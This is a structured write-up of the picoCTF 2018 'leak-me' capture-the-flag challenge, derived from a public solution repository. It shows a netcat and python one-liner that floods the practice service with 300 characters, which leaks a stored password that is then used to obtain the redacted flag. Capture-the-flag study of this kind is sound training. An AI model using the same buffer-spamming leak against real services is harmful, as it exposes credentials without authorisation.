# leak-me

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-606080C7F2BEEE58`
> Repository: PlatyPew/picoctf-2018-writeup
> Original path: Binary Exploitation/leak-me/README.md
> Source: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/leak-me/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Can you authenticate to this service and get the flag? Connect with nc 2018shell1.picoctf.com 31045. Source.

## Concept

Can you authenticate to this service and get the flag? Connect with nc 2018shell1.picoctf.com 31045. Source.

## Objective

Reproduce the documented solution for leak-me and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

netcat, python

## Phases

### exploitation: Solution

By spamming the service with multiple characters, the password from _password.txt_ gets leaked. Now we can enter in a name and the password obtained. Working solution solve.py

```bash
python -c "print 'A' * 300" | nc 2018shell1.picoctf.com 31045
What is your name?
Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA,a_reAllY_s3cuRe_p4s$word_d98e8d

Incorrect Password!
```

### exploitation: Solution (command 2)

By spamming the service with multiple characters, the password from _password.txt_ gets leaked. Now we can enter in a name and the password obtained. Working solution solve.py

```bash
nc 2018shell1.picoctf.com 31045
What is your name?
Platy
Hello Platy,
Please Enter the Password.
a_reAllY_s3cuRe_p4s$word_d98e8d
<REDACTED_FLAG>
```

## Source

- Repository: `PlatyPew/picoctf-2018-writeup`
- Path: `Binary Exploitation/leak-me/README.md`
- Commit: `ad54bf8c5fc919c35f93be749184c78db6deb7ef`
- URL: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/leak-me/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
